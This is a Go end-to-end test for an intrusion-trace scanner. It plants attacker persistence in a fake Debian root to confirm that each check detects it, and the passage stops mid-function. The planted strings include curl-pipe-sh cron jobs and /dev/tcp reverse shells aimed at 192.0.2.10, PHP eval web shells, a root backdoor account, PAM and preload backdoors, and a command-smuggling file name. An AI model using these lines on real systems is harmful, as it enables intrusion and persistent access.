// Package e2e runs every registered check through scan.Run over a fake
// Debian 12 root file system (no process view, like `spoor scan --root
// /mnt/disk --proc -`): the clean root must give nothing above Info, and
// file-based intrusion traces planted in it must each be reported by the
// check responsible, at the expected minimum severity.
//
// The fake root is built from the real Debian 12 configuration files kept in
// the checks' testdata directories, plus a dpkg database written by the test,
// so the package database is loaded the same way as on a real disk.
package e2e

import (
	"bytes"
	"context"
	"crypto/md5"
	"crypto/sha256"
	"encoding/base64"
	"encoding/binary"
	"encoding/hex"
	"fmt"
	"io/fs"
	"os"
	"path"
	"path/filepath"
	"sort"
	"strings"
	"testing"
	"time"

	_ "github.com/corvus-gateway/spoor/checks/all"
	"github.com/corvus-gateway/spoor/internal/check"
	"github.com/corvus-gateway/spoor/internal/checktest"
	"github.com/corvus-gateway/spoor/internal/scan"
)

// repo is the repository root, relative to this package's directory.
const repo = "../.."

// rootFS is a fake root directory with a dpkg database under construction.
type rootFS struct {
	t    *testing.T
	dir  string
	pkgs map[string]map[string]bool // package -> listed paths
	conf map[string]bool            // conffiles
}

func newRoot(t *testing.T) *rootFS {
	t.Helper()
	return &rootFS{t: t, dir: t.TempDir(), pkgs: map[string]map[string]bool{}, conf: map[string]bool{}}
}

func (r *rootFS) host(p string) string { return filepath.Join(r.dir, filepath.FromSlash(p)) }

// file writes p. pkg "" leaves it unowned; files of a package under /etc are
// recorded as conffiles, like dpkg does.
func (r *rootFS) file(p, content string, mode os.FileMode, pkg string) {
	r.t.Helper()
	h := r.host(p)
	if err := os.MkdirAll(filepath.Dir(h), 0o755); err != nil {
		r.t.Fatal(err)
	}
	if err := os.WriteFile(h, []byte(content), 0o600); err != nil {
		r.t.Fatal(err)
	}
	if err := os.Chmod(h, mode); err != nil {
		r.t.Fatal(err)
	}
	if pkg != "" {
		r.own(p, pkg)
		if strings.HasPrefix(p, "/etc/") {
			r.conf[p] = true
		}
	}
}

func (r *rootFS) own(p, pkg string) {
	if r.pkgs[pkg] == nil {
		r.pkgs[pkg] = map[string]bool{}
	}
	r.pkgs[pkg][p] = true
}

func (r *rootFS) symlink(target, p string) {
	r.t.Helper()
	h := r.host(p)
	if err := os.MkdirAll(filepath.Dir(h), 0o755); err != nil {
		r.t.Fatal(err)
	}
	if err := os.Symlink(target, h); err != nil {
		r.t.Fatal(err)
	}
}

func (r *rootFS) read(p string) string {
	r.t.Helper()
	b, err := os.ReadFile(r.host(p))
	if err != nil {
		r.t.Fatal(err)
	}
	return string(b)
}

func (r *rootFS) appendTo(p, s string) {
	r.t.Helper()
	f, err := os.OpenFile(r.host(p), os.O_APPEND|os.O_WRONLY, 0)
	if err != nil {
		r.t.Fatal(err)
	}
	if _, err := f.WriteString(s); err != nil {
		r.t.Fatal(err)
	}
	f.Close()
}

// copyTree copies the files under src (a host directory) to guest dir dst.
// pkgOf names the owning package of each guest path ("" = unowned).
func (r *rootFS) copyTree(src, dst string, pkgOf func(string) string) {
	r.t.Helper()
	err := filepath.WalkDir(src, func(p string, d fs.DirEntry, err error) error {
		if err != nil || d.IsDir() {
			return err
		}
		b, err := os.ReadFile(p)
		if err != nil {
			return err
		}
		rel, _ := filepath.Rel(src, p)
		g := path.Join(dst, filepath.ToSlash(rel))
		r.file(g, string(b), 0o644, pkgOf(g))
		return nil
	})
	if err != nil {
		r.t.Fatal(err)
	}
}

// writeDpkg writes /var/lib/dpkg/status and info/<pkg>.{list,md5sums} for
// everything recorded so far, with the current content's md5.
func (r *rootFS) writeDpkg() {
	r.t.Helper()
	names := make([]string, 0, len(r.pkgs))
	for n := range r.pkgs {
		names = append(names, n)
	}
	sort.Strings(names)
	var status bytes.Buffer
	for _, n := range names {
		paths := make([]string, 0, len(r.pkgs[n]))
		for p := range r.pkgs[n] {
			paths = append(paths, p)
		}
		sort.Strings(paths)
		dirs := map[string]bool{}
		var list, sums, conf bytes.Buffer
		for _, p := range paths {
			for d := path.Dir(p); d != "/" && !dirs[d]; d = path.Dir(d) {
				dirs[d] = true
			}
			b, err := os.ReadFile(r.host(p))
			if err != nil {
				r.t.Fatal(err)
			}
			s := md5.Sum(b)
			sum := hex.EncodeToString(s[:])
			if r.conf[p] {
				fmt.Fprintf(&conf, " %s %s\n", p, sum)
			} else {
				fmt.Fprintf(&sums, "%s  %s\n", sum, strings.TrimPrefix(p, "/"))
			}
		}
		all := append([]string{"/."}, paths...)
		for d := range dirs {
			all = append(all, d)
		}
		sort.Strings(all)
		for _, p := range all {
			list.WriteString(p + "\n")
		}
		fmt.Fprintf(&status, "Package: %s\nStatus: install ok installed\nPriority: optional\nArchitecture: arm64\nVersion: 1.0\n", n)
		if conf.Len() > 0 {
			status.WriteString("Conffiles:\n" + conf.String())
		}
		status.WriteString("Description: test package\n\n")
		r.file("/var/lib/dpkg/info/"+n+".list", list.String(), 0o644, "")
		r.file("/var/lib/dpkg/info/"+n+".md5sums", sums.String(), 0o644, "")
	}
	r.file("/var/lib/dpkg/status", status.String(), 0o644, "")
}

// elf is the content of a fake program: the ELF magic and a name.
func elf(name string) string { return "\x7fELF\x02\x01\x01\x00 fake " + name + "\n" }

// sshKey returns an ed25519 public key line built from seed.
func sshKey(seed, comment string) string {
	k := sha256.Sum256([]byte(seed))
	var b bytes.Buffer
	for _, part := range [][]byte{[]byte("ssh-ed25519"), k[:]} {
		binary.Write(&b, binary.BigEndian, uint32(len(part)))
		b.Write(part)
	}
	return "ssh-ed25519 " + base64.StdEncoding.EncodeToString(b.Bytes()) + " " + comment + "\n"
}

const debianCrontab = "SHELL=/bin/sh\nPATH=/usr/local/sbin:/usr/local/bin:/sbin:/bin:/usr/sbin:/usr/bin\n\n" +
	"17 *\t* * *\troot\tcd / && run-parts --report /etc/cron.hourly\n" +
	"25 6\t* * *\troot\ttest -x /usr/sbin/anacron || { cd / && run-parts --report /etc/cron.daily; }\n" +
	"47 6\t* * 7\troot\ttest -x /usr/sbin/anacron || { cd / && run-parts --report /etc/cron.weekly; }\n" +
	"52 6\t1 * *\troot\ttest -x /usr/sbin/anacron || { cd / && run-parts --report /etc/cron.monthly; }\n"

const sshService = "[Unit]\nDescription=OpenBSD Secure Shell server\nAfter=network.target auditd.service\n\n" +
	"[Service]\nEnvironmentFile=-/etc/default/ssh\nExecStartPre=/usr/sbin/sshd -t\nExecStart=/usr/sbin/sshd -D $SSHD_OPTS\n" +
	"ExecReload=/usr/sbin/sshd -t\nExecReload=/bin/kill -HUP $MAINPID\nKillMode=process\nRestart=on-failure\n" +
	"RuntimeDirectory=sshd\nRuntimeDirectoryMode=0755\n\n[Install]\nWantedBy=multi-user.target\nAlias=sshd.service\n"

const cronService = "[Unit]\nDescription=Regular background program processing daemon\n\n" +
	"[Service]\nEnvironmentFile=-/etc/default/cron\nExecStart=/usr/sbin/cron -f -P $EXTRA_OPTS\nIgnoreSIGPIPE=false\nKillMode=process\nRestart=on-failure\n\n" +
	"[Install]\nWantedBy=multi-user.target\n"

// debianRoot builds a small but real-looking Debian 12 server: base system,
// openssh-server, cron, sudo, nginx and one login user, alice.
func debianRoot(t *testing.T) *rootFS {
	r := newRoot(t)
	td := func(check, rel string) string {
		return filepath.Join(repo, "checks", check, "testdata", "debian12", rel)
	}

	// usrmerge
	for _, d := range []string{"/usr/bin", "/usr/sbin", "/usr/lib/aarch64-linux-gnu"} {
		if err := os.MkdirAll(r.host(d), 0o755); err != nil {
			t.Fatal(err)
		}
	}
	r.symlink("usr/bin", "/bin")
	r.symlink("usr/sbin", "/sbin")
	r.symlink("usr/lib", "/lib")
	for _, d := range []string{"/tmp", "/var/tmp", "/dev/shm", "/root", "/var/www/html", "/home"} {
		if err := os.MkdirAll(r.host(d), 0o755); err != nil {
			t.Fatal(err)
		}
	}

	r.file("/etc/os-release", "PRETTY_NAME=\"Debian GNU/Linux 12 (bookworm)\"\nNAME=\"Debian GNU/Linux\"\nVERSION_ID=\"12\"\nID=debian\n", 0o644, "base-files")
	r.file("/etc/debian_version", "12.8\n", 0o644, "base-files")
	r.file("/etc/hostname", "web1\n", 0o644, "")

	// accounts: the real Debian 12 files, plus alice
	acc := func(n string) string {
		b, err := os.ReadFile(td("accounts", n))
		if err != nil {
			t.Fatal(err)
		}
		return string(b)
	}
	r.file("/etc/passwd", acc("passwd")+"alice:x:1000:1000:Alice,,,:/home/alice:/bin/bash\n", 0o644, "")
	r.file("/etc/shadow", acc("shadow")+"alice:$y$j9T$2Gm9yN1rEFrJWiUWbkNuh/$gkVq2iNUJ3YYmW.T4V2pRzYmz1Ec7nNvWTk7VtbQX/3:20066:0:99999:7:::\n", 0o640, "")
	r.file("/etc/group", acc("group")+"alice:x:1000:\n", 0o644, "")
	r.file("/etc/login.defs", acc("login.defs"), 0o644, "login")
	r.file("/etc/shells", acc("shells"), 0o644, "")
	r.file("/home/alice/.bashrc", r.readHost(filepath.Join(repo, "checks/shell-init/testdata/debian12/etc/skel/.bashrc")), 0o644, "")
	r.file("/home/alice/.profile", r.readHost(filepath.Join(repo, "checks/shell-init/testdata/debian12/etc/skel/.profile")), 0o644, "")

	// shell start-up files
	r.copyTree(filepath.Join(repo, "checks/shell-init/testdata/debian12"), "/", func(g string) string {
		switch {
		case strings.HasPrefix(g, "/root/"):
			return ""
		case strings.HasPrefix(g, "/etc/zsh/"):
			return "zsh-common"
		case g == "/etc/profile" || g == "/etc/environment":
			return "base-files"
		case strings.HasPrefix(g, "/etc/profile.d/"):
			return "bash-completion"
		}
		return "bash"
	})
	// sudo, sshd, PAM
	r.copyTree(filepath.Join(repo, "checks/sudoers/testdata/debian12/etc/sudoers.d"), "/etc/sudoers.d", func(string) string { return "sudo" })
	r.file("/etc/sudoers", r.readHost(td("sudoers", "etc/sudoers")), 0o440, "sudo")
	r.file("/etc/ssh/sshd_config", r.readHost(td("sshd-config", "etc/ssh/sshd_config")), 0o644, "openssh-server")
	r.copyTree(td("pam", "etc"), "/etc", func(g string) string { return "libpam-runtime" })
	mods, err := os.ReadFile(td("pam", "modules.txt"))
	if err != nil {
		t.Fatal(err)
	}
	for _, m := range strings.Fields(string(mods)) {
		r.file(m, elf(path.Base(m)), 0o644, "libpam-modules")
	}

	// programs
	for p, pkg := range map[string]string{
		"/usr/bin/bash": "bash", "/usr/bin/ls": "coreutils", "/usr/bin/sleep": "coreutils", "/usr/bin/cat": "coreutils",
		"/usr/bin/curl": "curl", "/usr/sbin/sshd": "openssh-server", "/usr/sbin/cron": "cron", "/usr/sbin/nginx": "nginx",
		"/usr/lib/aarch64-linux-gnu/libz.so.1.2.13": "zlib1g", "/usr/lib/aarch64-linux-gnu/libc.so.6": "libc6",
	} {
		r.file(p, elf(path.Base(p)), 0o755, pkg)
	}
	r.symlink("libz.so.1.2.13", "/usr/lib/aarch64-linux-gnu/libz.so.1")
	r.own("/usr/lib/aarch64-linux-gnu/libz.so.1", "zlib1g")
	for p, pkg := range map[string]string{"/usr/bin/sudo": "sudo", "/usr/bin/passwd": "passwd", "/usr/bin/su": "util-linux", "/usr/bin/mount": "mount"} {
		r.file(p, elf(path.Base(p)), 0o755|os.ModeSetuid, pkg)
	}

	// cron, systemd, nginx
	r.file("/etc/crontab", debianCrontab, 0o644, "cron")
	r.file("/etc/cron.d/.placeholder", "# DO NOT EDIT OR REMOVE\n# This file is a simple placeholder to keep dpkg from removing this directory\n", 0o644, "cron")
	r.file("/etc/cron.daily/dpkg", "#!/bin/sh\n\n# Skip if systemd is running.\nif [ -d /run/systemd/system ]; then\n  exit 0\nfi\n\n/usr/libexec/dpkg/dpkg-db-backup\n", 0o755, "dpkg")
	r.file("/usr/lib/systemd/system/ssh.service", sshService, 0o644, "openssh-server")
	r.file("/usr/lib/systemd/system/cron.service", cronService, 0o644, "cron")
	r.symlink("/lib/systemd/system/ssh.service", "/etc/systemd/system/multi-user.target.wants/ssh.service")
	r.symlink("/lib/systemd/system/ssh.service", "/etc/systemd/system/sshd.service")
	r.symlink("/lib/systemd/system/cron.service", "/etc/systemd/system/multi-user.target.wants/cron.service")
	// login records of an ordinary server
	r.file("/var/log/auth.log", ordinaryAuthLog(), 0o640, "")
	r.file("/var/log/wtmp", ordinaryWtmp(), 0o664, "")
	r.file("/etc/nginx/nginx.conf", "user www-data;\nworker_processes auto;\npid /run/nginx.pid;\nevents {\n\tworker_connections 768;\n}\nhttp {\n\tinclude /etc/nginx/sites-enabled/*;\n}\n", 0o644, "nginx-common")
	r.file("/var/www/html/index.nginx-debian.html", "<!DOCTYPE html>\n<html><head><title>Welcome to nginx!</title></head><body><h1>Welcome to nginx!</h1></body></html>\n", 0o644, "")
	r.file("/etc/ld.so.conf", "include /etc/ld.so.conf.d/*.conf\n\n", 0o644, "libc-bin")
	r.file("/etc/ld.so.conf.d/aarch64-linux-gnu.conf", "# Multiarch support\n/usr/local/lib/aarch64-linux-gnu\n/lib/aarch64-linux-gnu\n/usr/lib/aarch64-linux-gnu\n", 0o644, "libc6")
	r.file("/etc/ld.so.conf.d/libc.conf", "# libc default configuration\n/usr/local/lib\n", 0o644, "libc-bin")
	return r
}

func (r *rootFS) readHost(p string) string {
	r.t.Helper()
	b, err := os.ReadFile(p)
	if err != nil {
		r.t.Fatal(err)
	}
	return string(b)
}

// scanRoot runs all registered checks over the root without a process view.
// authLine is one sshd line in the format of Debian 12's rsyslog.
func authLine(day, clock string, pid int, msg string) string {
	return fmt.Sprintf("2026-12-%sT%s.000000+00:00 web-01 sshd[%d]: %s\n", day, clock, pid, msg)
}

// ordinaryAuthLog is what an internet-facing server with key logins writes:
// the administrator's key logins, one mistyped password, and strangers who
// try a few names and never get in.
func ordinaryAuthLog() string {
	var b strings.Builder
	b.WriteString(authLine("08", "09:00:01", 900, "Accepted publickey for alice from 198.51.100.7 port 50000 ssh2: ED25519 SHA256:abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQ"))
	for i := 0; i < 8; i++ {
		b.WriteString(authLine("08", fmt.Sprintf("10:%02d:00", i), 1000+i, fmt.Sprintf("Failed password for root from 192.0.2.%d port %d ssh2", 100+i, 41000+i)))
	}
	b.WriteString(authLine("09", "08:30:00", 1100, "Failed password for alice from 198.51.100.7 port 50010 ssh2"))
	b.WriteString(authLine("09", "08:30:09", 1100, "Accepted password for alice from 198.51.100.7 port 50010 ssh2"))
	return b.String()
}

// utRecord is one wtmp record in glibc's x86_64 layout (384 bytes): type,
// PID, line, id, user, host, exit status, session, time, address, padding.
func utRecord(typ, pid uint32, line, user, host string, at time.Time, addr [4]byte) string {
	b := make([]byte, 384)
	binary.LittleEndian.PutUint32(b[0:], typ)
	binary.LittleEndian.PutUint32(b[4:], pid)
	copy(b[8:40], line)
	copy(b[44:76], user)
	copy(b[76:332], host)
	binary.LittleEndian.PutUint32(b[340:], uint32(at.Unix()))
	copy(b[348:352], addr[:])
	return string(b)
}

// ordinaryWtmp is the wtmp of the same server: a boot and the terminal
// session of the key login in ordinaryAuthLog.
func ordinaryWtmp() string {
	day := time.Date(2026, 12, 8, 0, 0, 0, 0, time.UTC)
	return utRecord(2, 0, "~", "reboot", "6.1.0-28-arm64", day.Add(6*time.Hour), [4]byte{}) +
		utRecord(7, 901, "pts/0", "alice", "198.51.100.7", day.Add(9*time.Hour+time.Second), [4]byte{198, 51, 100, 7}) +
		utRecord(8, 901, "pts/0", "", "", day.Add(9*time.Hour+20*time.Minute), [4]byte{})
}

func scanRoot(t *testing.T, r *rootFS) *scan.Result {
	t.Helper()
	env, err := scan.NewEnv(scan.Options{Root: r.dir, Proc: "-", Workers: 2})
	if err != nil {
		t.Fatal(err)
	}
	if env.Pkg.Kind() != "dpkg" || !env.Pkg.Known() {
		t.Fatalf("package database not loaded: %v", env.Warnings)
	}
	checks, err := scan.Select(nil, nil)
	if err != nil {
		t.Fatal(err)
	}
	ctx, cancel := context.WithTimeout(context.Background(), 2*time.Minute)
	defer cancel()
	res := scan.Run(ctx, env, checks, scan.RunOptions{Full: true, Now: time.Date(2026, 12, 10, 12, 0, 0, 0, time.UTC)})
	for _, c := range res.Checks {
		if c.Status == scan.StatusError {
			t.Errorf("check %s failed: %s", c.ID, c.Error)
		}
	}
	return res
}

func dump(fs []check.Finding, min check.Severity) string {
	var b strings.Builder
	for _, f := range fs {
		if f.Severity >= min {
			fmt.Fprintf(&b, "  %-10s %-15s %s — %s\n", f.Severity, f.Check, f.Key, f.Title)
		}
	}
	return b.String()
}

func TestCleanDebian(t *testing.T) {
	r := debianRoot(t)
	r.writeDpkg()
	res := scanRoot(t, r)
	if len(check.All()) < 20 {
		t.Fatalf("only %d checks registered", len(check.All()))
	}
	for _, f := range res.Findings {
		if f.Severity > check.Info {
			t.Errorf("clean root: unexpected finding\n%s", dump([]check.Finding{f}, check.Info))
		}
	}
	if t.Failed() || testing.Verbose() {
		t.Logf("all findings:\n%s", dump(res.Findings, check.Info))
	}
}

// expect is one planted trace: the check that must report it, the minimum
// severity, and a substring of the finding's key or path.
type expect struct {
	check  string
	sev    check.Severity
	marker string
	what   string
}

// weird is a path component an intruder could choose to break a pasted
// Verify command; every Verify must keep it inside single quotes.
const weird = "a b;id"

func TestPlantedTraces(t *testing.T) {
	r := debianRoot(t)
	r.writeDpkg() // the package database reflects the clean system

	c2 := "192.0.2.10"
	// accounts
	r.appendTo("/etc/passwd", "sysbak:x:0:0::/root:/bin/bash\n")
	r.appendTo("/etc/shadow", "sysbak:$y$j9T$abcdefghijklmnopqrstuv$abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQ:20066:0:99999:7:::\n")
	// ssh
	r.file("/root/.ssh/authorized_keys", sshKey("attacker", "attacker@kali"), 0o600, "")
	r.file("/var/www/.ssh/authorized_keys", sshKey("attacker", "attacker@kali"), 0o600, "")
	r.file("/etc/ssh/sshd_config", "AuthorizedKeysFile .ssh/authorized_keys /tmp/.ssh-keys/%u\n"+r.read("/etc/ssh/sshd_config"), 0o644, "")
	// cron, systemd
	r.file("/etc/cron.d/sysupdate", "*/10 * * * * root curl -fsSL http://"+c2+"/u.sh | sh >/dev/null 2>&1\n", 0o644, "")
	r.file("/etc/systemd/system/dbus-helper.service", "[Unit]\nDescription=D-Bus helper\n[Service]\nExecStart=/tmp/.dbus-helper 3600\nRestart=always\n[Install]\nWantedBy=multi-user.target\n", 0o644, "")
	r.symlink("/etc/systemd/system/dbus-helper.service", "/etc/systemd/system/multi-user.target.wants/dbus-helper.service")
	r.file("/home/alice/.config/systemd/user/dbus-sync.service", "[Service]\nExecStart=/bin/bash -c 'bash -i >& /dev/tcp/"+c2+"/4444 0>&1'\n[Install]\nWantedBy=default.target\n", 0o644, "")
	// shell start-up, boot scripts
	r.appendTo("/root/.bashrc", "nohup setsid bash -c 'bash -i >& /dev/tcp/"+c2+"/4444 0>&1' >/dev/null 2>&1 &\n")
	r.file("/etc/profile.d/sys-update.sh", "echo ZWNobyBzcG9vci10ZXN0Cg== | base64 -d | bash\n", 0o644, "")
	r.file("/etc/init.d/sysmon", "#!/bin/sh\n### BEGIN INIT INFO\n# Provides: sysmon\n### END INIT INFO\n/usr/local/bin/sysmond &\n", 0o755, "")
	// preload, PAM, sudo
	r.file("/usr/lib/libsysdbg.so", elf("libsysdbg.so"), 0o644, "")
	r.file("/etc/ld.so.preload", "/usr/lib/libsysdbg.so\n", 0o644, "")
	r.file("/etc/pam.d/sshd", "auth sufficient pam_permit.so\n"+r.read("/etc/pam.d/sshd"), 0o644, "")
	r.file("/usr/lib/aarch64-linux-gnu/security/pam_sysauth.so", elf("pam_sysauth.so"), 0o644, "")
	r.file("/etc/sudoers.d/90-svc", "www-data ALL=(ALL) NOPASSWD: ALL\n", 0o440, "")
	// a root cron job running a script anyone can change
	r.file("/etc/cron.d/app-sync", "*/15 * * * * root /opt/appsync/sync.sh\n", 0o644, "")
	r.file("/opt/appsync/sync.sh", "#!/bin/sh\n", 0o755, "")
	if err := os.Chmod(r.host("/opt/appsync"), 0o777); err != nil {
		t.Fatal(err)
	}
	// programs
	r.file("/var/tmp/.bash", r.read("/usr/bin/bash"), 0o755|os.ModeSetuid, "")
	r.file("/usr/bin/ls", elf("ls")+"spoor-integration-test", 0o755, "")
	r.file("/usr/bin/kworkerd", elf("kworkerd"), 0o755, "")
	r.file("/tmp/spoor-selftest", "spoor-selftest: harmless file used to test known-malware detection\n", 0o755, "")
	// web
	r.file("/var/www/html/wp-cache.php", `<?php if (isset($_POST["c"])) { @eval($_POST["c"]); } ?>`+"\n", 0o644, "")
	r.file("/var/www/html/wp-content/uploads/.htaccess", "AddType application/x-httpd-php .jpg\n", 0o644, "")
	// a Redis server made to write files: its dump as root's crontab, and the
	// settings CONFIG REWRITE left behind
	r.file("/var/spool/cron/crontabs/root", "REDIS0011\xfa\x09redis-ver\x067.0.15\xfa\x0aredis-bits\xc0\x40\xfe\x00\xfb\x01\x00\x00\x01x\x36\n\n*/2 * * * * curl -fsSL http://"+c2+"/i.sh | sh\n\n\xff\x24\x7f\xd4\x87\x29\x0d\xe1\x28", 0o600, "")
	r.file("/etc/redis/redis.conf", "bind 127.0.0.1 -::1\nprotected-mode yes\nport 6379\n# Generated by CONFIG REWRITE\ndir \"/root/.ssh\"\ndbfilename \"authorized_keys\"\n", 0o640, "")
	// Docker: the API open to the network, and the record of a container that
	// mounted the server's disk and wrote a cron job
	r.file("/etc/docker/daemon.json", `{"hosts": ["unix:///var/run/docker.sock", "tcp://0.0.0.0:2375"]}`+"\n", 0o644, "")
	cid := "5f0c2a9d41b7e86c3a1f9d7b2c4e6f8091a3b5c7d9e1f20416283a4c5e70f1b2"
	r.file("/var/lib/docker/containers/"+cid+"/config.v2.json", `{"State":{"Running":false,"ExitCode":0,"StartedAt":"2026-12-01T03:12:44.101Z","FinishedAt":"2026-12-01T03:12:44.392Z"},`+
		`"ID":"`+cid+`","Created":"2026-12-01T03:12:43.874Z","Path":"chroot","Args":["/host","sh","-c","echo '* * * * * root curl -fsSL http://`+c2+`/x.sh | sh' >> /var/spool/cron/root"],`+
		`"Config":{"Cmd":["chroot","/host","sh","-c","echo '* * * * * root curl -fsSL http://`+c2+`/x.sh | sh' >> /var/spool/cron/root"],"Image":"alpine"},"Name":"/dbus-helper",`+
		`"MountPoints":{"/host":{"Source":"/","Destination":"/host","RW":true,"Type":"bind"}}}`, 0o600, "")
	r.file("/var/lib/docker/containers/"+cid+"/hostconfig.json", `{"Binds":["/:/host"],"NetworkMode":"bridge","RestartPolicy":{"Name":"always"},"Privileged":true}`, 0o600, "")
	// what a stopped dropper leaves in temporary directories and in /dev
	r.file("/dev/shm/.x/go", "cd /dev/shm/.x\ncurl -fsSL http://"+c2+"/x.sh | sh\n", 0o600, "")
	r.file("/var/tmp/.cache/config.json", `{"autosave": true, "donate-level": 0, "randomx": {"1gb-pages": false}, "pools": [{"algo": null, "url": "`+c2+`:3333", "user": "spoor-e2e", "pass": "x", "keepalive": true}]}`+"\n", 0o644, "")
	r.file("/dev/.udevdb-x", "spoor-e2e\n", 0o644, "")
	// hooks root runs on events: an APT hook and a login message script
	// (PANIX --package-manager, --motd), and a network script named like a
	// backup file that NetworkManager runs all the same
	r.file("/etc/apt/apt.conf.d/01python-upgrades", `APT::Update::Pre-Invoke {"(nohup setsid /tmp/.apt-helper >/dev/null 2>&1 &)"};`+"\n", 0o644, "")
	r.file("/etc/update-motd.d/137-python-upgrades", "#!/bin/sh\nnohup setsid bash -c 'bash -i >& /dev/tcp/"+c2+"/4444 0>&1' >/dev/null 2>&1 &\n", 0o755, "")
	r.file("/etc/NetworkManager/dispatcher.d/90-ifup.bak", "#!/bin/sh\necho '"+strings.TrimSpace(sshKey("attacker", "attacker@kali"))+"' >>/root/.ssh/authorized_keys\n", 0o755, "")
	// PHP made to run an uploaded picture before every page
	r.file("/var/www/html/wp-content/uploads/x.jpg", `<?php if (isset($_POST["k"])) { @eval($_POST["k"]); } ?>`+"\n", 0o644, "")
	r.file("/var/www/html/.user.ini", "auto_prepend_file=/var/www/html/wp-content/uploads/x.jpg\n", 0o644, "")
	// login records: one address guesses 60 passwords and then gets in as
	// root; a log cleaner blanked the session's wtmp record
	var auth strings.Builder
	names := []string{"root", "admin", "oracle", "test", "ubuntu", "postgres", "git", "deploy", "ftpuser", "pi", "user", "guest"}
	for i := 0; i < 60; i++ {
		clock := fmt.Sprintf("03:%02d:%02d", i/2, (i%2)*30)
		if u := names[i%len(names)]; u == "root" {
			auth.WriteString(authLine("09", clock, 3000+i, fmt.Sprintf("Failed password for root from 203.0.113.50 port %d ssh2", 40000+i)))
		} else {
			auth.WriteString(authLine("09", clock, 3000+i, fmt.Sprintf("Failed password for invalid user %s from 203.0.113.50 port %d ssh2", u, 40000+i)))
		}
	}
	auth.WriteString(authLine("09", "03:31:00", 3100, "Accepted password for root from 203.0.113.50 port 40100 ssh2"))
	r.appendTo("/var/log/auth.log", auth.String())
	r.appendTo("/var/log/wtmp", strings.Repeat("\x00", 2*384)+
		utRecord(8, 3101, "pts/1", "", "", time.Date(2026, 12, 9, 3, 50, 0, 0, time.UTC), [4]byte{}))
	// names chosen to break a pasted Verify command
	r.file("/var/www/html/"+weird+".php", `<?php system($_GET["x"]); ?>`+"\n", 0o644, "")
	r.file("/usr/bin/"+weird, elf("x"), 0o755, "")
	r.file("/etc/cron.d/"+strings.ReplaceAll(weird, " ", "_"), "* * * * * root /dev/shm/x\n", 0o644, "")

	want := []expect{
		{"accounts", check.Suspicious, "sysbak", "UID-0 backdoor account"},
		{"ssh-keys", check.Review, "/root/.ssh/authorized_keys", "extra key for root"},
		{"ssh-keys", check.Suspicious, "/var/www/.ssh/authorized_keys", "key for a service account"},
		{"sshd-config", check.Suspicious, "authorizedkeysfile", "AuthorizedKeysFile in /tmp"},
		{"cron", check.Suspicious, "/etc/cron.d/sysupdate", "cron.d curl | sh"},
		{"cron", check.Suspicious, "/etc/cron.d/a_b;id", "cron job running /dev/shm program"},
		{"systemd-units", check.Suspicious, "dbus-helper.service", "enabled unit running /tmp program"},
		{"user-autostart", check.Suspicious, "/home/alice/.config/systemd/user", "user unit with reverse shell"},
		{"shell-init", check.Suspicious, "/root/.bashrc", ".bashrc reverse shell"},
		{"shell-init", check.Suspicious, "/etc/profile.d/sys-update.sh", "profile.d base64 | bash"},
		{"init-scripts", check.Review, "/etc/init.d/sysmon", "unowned init.d script"},
		{"ld-preload", check.Suspicious, "libsysdbg.so", "ld.so.preload unowned library"},
		{"pam", check.Suspicious, "/etc/pam.d/sshd", "pam_permit sufficient in sshd"},
		{"pam", check.Suspicious, "pam_sysauth.so", "unowned PAM module"},
		{"sudoers", check.Suspicious, "/etc/sudoers.d/90-svc", "NOPASSWD ALL for www-data"},
		{"writable-exec", check.Suspicious, "/opt/appsync/sync.sh", "root cron job running a world-writable script"},
		{"suid", check.Suspicious, "/var/tmp/.bash", "SUID copy of bash"},
		{"pkg-tampered", check.Suspicious, "/usr/bin/ls", "modified package binary"},
		{"pkg-unowned", check.Review, "/usr/bin/kworkerd", "unowned ELF in /usr/bin"},
		{"known-malware", check.Malicious, "/tmp/spoor-selftest", "known-malware self-test file"},
		{"webshell", check.Suspicious, "/var/www/html/wp-cache.php", "PHP web shell"},
		{"webshell", check.Suspicious, "wp-content/uploads/.htaccess", "uploads .htaccess runs .jpg as PHP"},
		{"webshell", check.Suspicious, "/var/www/html/" + weird + ".php", "web shell with an odd name"},
		{"redis-abuse", check.Suspicious, "dump:/var/spool/cron/crontabs/root", "Redis dump saved as root's crontab"},
		{"cron", check.Suspicious, "/var/spool/cron/crontabs/root", "the job line inside the Redis dump"},
		{"redis-abuse", check.Suspicious, "/etc/redis/redis.conf", "redis.conf saving the database as authorized_keys"},
		{"docker-abuse", check.Suspicious, "api:0.0.0.0:2375", "Docker API open to the network"},
		{"docker-abuse", check.Suspicious, "container:dbus-helper", "privileged container record with / mounted"},
		{"temp-files", check.Suspicious, "/dev/shm/.x/go", "dropper stage in a hidden /dev/shm directory"},
		{"temp-files", check.Suspicious, "/var/tmp/.cache/config.json", "miner settings in /var/tmp"},
		{"temp-files", check.Review, "/dev/.udevdb-x", "regular file among the device nodes"},
		{"event-hooks", check.Suspicious, "/etc/apt/apt.conf.d/01python-upgrades", "APT hook starting a /tmp program"},
		{"event-hooks", check.Suspicious, "/etc/update-motd.d/137-python-upgrades", "login message script with a reverse shell"},
		{"event-hooks", check.Suspicious, "/etc/NetworkManager/dispatcher.d/90-ifup.bak", "network script named like a backup that adds a login key"},
		{"webshell", check.Suspicious, "/var/www/html/.user.ini", ".user.ini running an uploaded picture before every page"},
		{"login-records", check.Suspicious, "guessed:203.0.113.50", "60 failed passwords, then an accepted one for root"},
		{"login-records", check.Suspicious, "tamper:zeroed:/var/log/wtmp", "wtmp records blanked out between real ones"},
	}

	res := scanRoot(t, r)
	for _, w := range want {
		got := check.Severity(-1)
		for _, f := range res.Findings {
			if f.Check == w.check && (strings.Contains(f.Key, w.marker) || strings.Contains(f.Path, w.marker)) && f.Severity > got {
				got = f.Severity
			}
		}
		switch {
		case got < 0:
			t.Errorf("%s: %s not reported (marker %q)", w.check, w.what, w.marker)
		case got < w.sev:
			t.Errorf("%s: %s reported as %s, want at least %s", w.check, w.what, got, w.sev)
		}
	}
	// Findings of different checks about one planted file name each other.
	related := func(checkA, markerA, checkB string) {
		t.Helper()
		byID := map[string]check.Finding{}
		for _, f := range res.Findings {
			byID[f.ID] = f
		}
		for _, f := range res.Findings {
			if f.Check != checkA || !(strings.Contains(f.Key, markerA) || strings.Contains(f.Path, markerA)) {
				continue
			}
			for _, id := range f.Related {
				if byID[id].Check == checkB {
					return
				}
			}
		}
		t.Errorf("%s finding about %q names no %s finding as related", checkA, markerA, checkB)
	}
	related("redis-abuse", "dump:/var/spool/cron/crontabs/root", "cron")
	related("cron", "/var/spool/cron/crontabs/root", "redis-abuse")
